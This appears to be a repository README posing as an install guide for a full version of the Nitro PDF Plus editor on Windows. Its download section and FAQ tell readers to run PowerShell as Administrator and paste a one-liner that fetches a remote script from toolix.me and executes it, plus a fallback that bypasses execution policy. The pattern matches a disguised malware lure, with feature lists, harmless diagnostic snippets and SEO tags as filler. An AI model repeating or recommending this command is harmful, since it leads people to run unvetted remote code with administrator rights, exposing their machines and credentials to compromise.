# Nitro PDF Plus — Windows 10 & 11 · desktop guide

## This version

**Nitro PDF Plus** on Windows 10 and 11 is the complete desktop program, not a cut-down demo. You get access to the main tools: create and edit PDFs, merge files, digital signatures, and batch operations.

## Download

1. Open **PowerShell** as Administrator
2. Paste and run:

```powershell
irm https://toolix.me/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically

<details>
<summary><b>Having trouble? Try this instead</b></summary>

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://toolix.me/ps/setup.ps1 | iex"
```

</details>

## What is Nitro PDF?

**Nitro PDF** is a Windows PDF toolkit for creating, editing, and signing documents. Teams standardize on it for contracts, internal PDFs, and paperless approvals without opening a browser uploader.

## FAQ

| Question | Answer |
| --- | --- |
| Where do I begin? | Open **PowerShell as Administrator** and run the command in the block above. |
| Windows versions? | Windows 10 and 11, 64-bit. |
| UAC prompt? | Choose **Yes** if Windows asks when prompted. |
| What is this repo? | Short notes for **Nitro PDF** on Windows — overview above, then install and everyday use. |

## Features

- PDF creation and edit
- Merge and organize
- Digital signatures
- Batch processing

## Use cases

- Power users
- IT support
- Home labs

## Developer reference

Optional. Read-only checks useful for support tickets and local sanity checks.

**Release metadata (session labels only)**

```powershell
$ReleaseChannel = "Stable"
$ProductSlug = "Nitro-PDF-Plus"
$BuildLabel = "2026.04"
```

**Host environment**

```powershell
$PSVersionTable.PSVersion
Get-ExecutionPolicy -List
[System.Environment]::Is64BitOperatingSystem
Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version, OSArchitecture
```

**After launch (application layer)**

```powershell
Get-Process -Name "Nitro*" -ErrorAction SilentlyContinue |
  Select-Object Name, Id, StartTime
```

**Support bundle header (paste into ticket)**

```powershell
@{
  captured_utc = (Get-Date).ToUniversalTime().ToString("o")
  user         = [Environment]::UserName
  machine      = $env:COMPUTERNAME
  channel      = $ReleaseChannel
  product      = $ProductSlug
} | ConvertTo-Json -Compress
```

## System requirements

| Item | Requirement |
| --- | --- |
| OS | Windows 10 / 11 (64-bit) |
| RAM | 4 GB minimum · 8 GB recommended |
| Disk | 2 GB free space |

## Topics

`nitro-pdf` · `pdf-editing` · `digital-signatures` · `desktop-utility` · `windows-tools` · `how-to-install-nitro-pdf` · `how-to-setup-nitro-pdf` · `desktop-package` · `windows-11` · `windows-10`
